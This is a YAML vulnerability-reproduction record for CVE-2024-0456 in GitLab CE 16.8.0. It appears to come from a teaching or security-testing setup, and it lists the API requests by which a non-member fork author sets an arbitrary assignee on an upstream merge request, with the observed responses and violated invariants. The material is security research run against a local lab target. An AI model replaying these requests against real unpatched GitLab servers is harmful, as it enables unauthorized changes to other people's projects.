---
id: E-GL-MR-ASSIGNEE-001-04
title: "Bypass reproduction on pre-patch CE 16.8.0 via fork non-member MR author"
scenario_ref: S-GL-MR-ASSIGNEE-001
objective: >
  Reproduce CVE-2024-0456 by using a non-member attacker who creates a merge
  request from a fork into upstream, then assigns an arbitrary user through API
  assignee mutation parameters.
setup:
  env:
    BASE: "http://localhost:8941"
    UPSTREAM_PROJECT_ID: "6"
    UPSTREAM_PROJECT_PATH: "owner-user/cve0456-upstream-1772420051"
    FORK_PROJECT_ID: "7"
    FORK_PROJECT_PATH: "outsider/cve0456-upstream-1772420051"
    MR_IID: "1"
    OWNER_ID: "2"
    OUTSIDER_ID: "4"
    ARBITRARY_ASSIGNEE_ID: "1"
  preconditions:
    - "GitLab CE 16.8.0 (pre-fix) is reachable at localhost:8941."
    - "Upstream project owner-user/cve0456-upstream-1772420051 is public."
    - "Outsider user forks upstream and authors MR from fork to upstream."
    - "Outsider is not a member of upstream project (members/all contains only owner id 2)."
base_setup:
  description: "Observe initial assignee state on outsider-authored upstream MR."
  actor: "outsider (id 4, non-member of upstream)"
base_action:
  steps:
    - order: 1
      description: "Read MR assignee state before mutation."
      request:
        method: GET
        path: "/api/v4/projects/${UPSTREAM_PROJECT_ID}/merge_requests/${MR_IID}"
        headers:
          PRIVATE-TOKEN: "<OUTSIDER_PAT>"
base_expected:
  outcome: "Initial MR assignees are empty."
  invariants:
    - invariant: INV-GL-MR-ASSIGNEE-IS-MEMBER
      expected_state: HOLDS
att_setup:
  description: "Mutate assignee fields through API as non-member MR author."
  actor: "outsider (id 4)"
att_action:
  steps:
    - order: 1
      description: "Update using assignee_ids with arbitrary user id 1."
      request:
        method: PUT
        path: "/api/v4/projects/${UPSTREAM_PROJECT_ID}/merge_requests/${MR_IID}?assignee_ids[]=1"
        headers:
          PRIVATE-TOKEN: "<OUTSIDER_PAT>"
    - order: 2
      description: "Update using deprecated assignee_id=1."
      request:
        method: PUT
        path: "/api/v4/projects/${UPSTREAM_PROJECT_ID}/merge_requests/${MR_IID}"
        headers:
          PRIVATE-TOKEN: "<OUTSIDER_PAT>"
        body:
          assignee_id: 1
    - order: 3
      description: "Read MR from owner context to confirm persisted assignee."
      request:
        method: GET
        path: "/api/v4/projects/${UPSTREAM_PROJECT_ID}/merge_requests/${MR_IID}"
        headers:
          PRIVATE-TOKEN: "<OWNER_PAT>"
att_expected:
  outcome: "Requests should be rejected because outsider is not upstream member."
  invariants:
    - invariant: INV-GL-MR-ASSIGNEE-IS-MEMBER
      expected_state: HOLDS
    - invariant: INV-GL-MR-ASSIGN-AUTHZ
      expected_state: HOLDS
    - invariant: INV-GL-API-UI-PARITY
      expected_state: HOLDS
observations:
  executed_at: "2026-03-02T08:25:02+0530"
  environment: "Docker target gitlab-cve-2024-0456-prepatch (gitlab/gitlab-ce:16.8.0-ce.0)."
  base_results:
    status_code: 200
    response_body: "MR !1 assignees were [] before attack."
  att_results:
    outsider_membership_check:
      status_code: 200
      response_body: "members/all for upstream returned [2]; outsider id 4 absent."
    assignee_ids_update:
      status_code: 200
      response_body: "assignees became [1]."
    deprecated_assignee_id_update:
      status_code: 200
      response_body: "assignees remained [1]."
    owner_post_read:
      status_code: 200
      response_body: "owner read confirms assignees [1] on upstream MR authored by outsider."
  delta:
    summary: >
      Non-member outsider (not present in upstream membership) successfully set an
      arbitrary assignee via API and state persisted in the target upstream MR.
      This violates membership-scoped assignee authorization.
    differences:
      - aspect: "Assignee state transition"
        baseline: "assignees []"
        attack: "assignees [1]"
        significance: "Unauthorized assignee mutation accepted and persisted."
      - aspect: "Authorization outcome"
        baseline: "No privileged mutation attempted."
        attack: "200 OK on outsider mutation request."
        significance: "Authorization check missing or bypassed."
      - aspect: "Legacy parameter behavior"
        baseline: "not applicable"
        attack: "deprecated assignee_id path also accepted."
        significance: "Bypass covers both current and legacy assignee params."
    invariant_states:
      - invariant: INV-GL-MR-ASSIGNEE-IS-MEMBER
        state: VIOLATED
        evidence: "Assigned user id 1 despite non-member attacker context."
      - invariant: INV-GL-MR-ASSIGN-AUTHZ
        state: VIOLATED
        evidence: "Non-member outsider mutation returned 200 and changed assignee state."
      - invariant: INV-GL-API-UI-PARITY
        state: VIOLATED
        evidence: "API accepted assignment mutation not expected for non-member author context."
verdict:
  result: VIOLATION_CONFIRMED
  summary: >
    CVE-2024-0456 bypass reproduced on local CE 16.8.0 using the fork/non-member
    MR-author topology. API assignee mutation allowed outsider to assign arbitrary
    user id 1 on upstream MR.
  confidence: HIGH
  recommendations:
    - "Use this exploration as the primary classroom exploit path."
    - "Retain the previously captured topology-sensitive negative control exploration."
status: DRAFT
version: "0.1.0"
---
